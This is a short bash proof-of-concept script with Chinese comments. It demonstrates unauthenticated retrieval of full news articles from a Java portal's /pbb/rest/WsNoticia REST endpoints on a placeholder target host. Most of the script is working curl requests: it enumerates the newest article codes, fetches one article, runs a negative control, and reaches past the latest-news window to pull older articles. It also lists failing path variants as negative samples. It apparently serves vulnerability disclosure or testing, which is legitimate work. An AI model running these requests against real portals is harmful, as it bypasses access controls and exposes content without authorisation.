#!/usr/bin/env bash
# 未认证按新闻码读取门户新闻全文（Java 门户 /rest/WsNoticia 系列）
# 用法：HOST=https://<TARGET_HOST> bash poc.sh <codigo> [codigoDiretorio] [localizacao]
set -u
HOST="${HOST:-https://<TARGET_HOST>}"
CODE="${1:-68862}"
DIR="${2:-3367}"      # 新闻自身的 publication.codigoDiretorio，不是门户目录
LOC="${3:-2}"         # publication.localizacao

req() { # $1=path
  local out hdr
  hdr=$(mktemp); out=$(mktemp)
  curl -sk --noproxy '*' -m 60 -A 'Mozilla/5.0' -H 'Accept: application/json' \
       -D "$hdr" -o "$out" -w '%{http_code} %{size_download}B' "${HOST}$1"
  echo
  grep -iE '^(HTTP/|content-type|server)' "$hdr" || true
  head -c 400 "$out"; echo
  echo "md5=$(md5sum < "$out" | cut -d' ' -f1)  body=$out"
  rm -f "$hdr"
}

echo "=== [1] 码源：最新 N 条（取 noticias[].publicacao.codigoDiretorio / codigo / localizacao） ==="
req "/pbb/rest/WsUltimasBB/502496/502496/1/1/3600/1/2"
sleep 13

echo "=== [2] 单条新闻全文（应 200 + 2964B 级 JSON） ==="
req "/pbb/rest/WsNoticia/detalhes/502496/${DIR}/3600/${LOC}/${CODE}"
sleep 13

echo "=== [3] 否定对照：不存在的码（应 204 + 0B） ==="
req "/pbb/rest/WsNoticia/detalhes/502496/${DIR}/3600/${LOC}/999999999"
sleep 13

echo "=== [4] 越过最新窗口取历史新闻（示例 2013 年 36023，应 200） ==="
req "/pbb/rest/WsNoticiaAberta/502496/${DIR}/${LOC}/1/1/3600/5/36023"

# 反面样本（全部 204，用于排除误判）：
#   /pbb/rest/WsNoticia/detalhe/502496/502496/3600/2/68862     -> 204  (路径少 s + diretorioFilho 错)
#   /pbb/rest/WsNoticiaAberta/502496/502496/2/1/1/3600/5/68862 -> 204  (diretorioFilho 必须为新闻自身目录)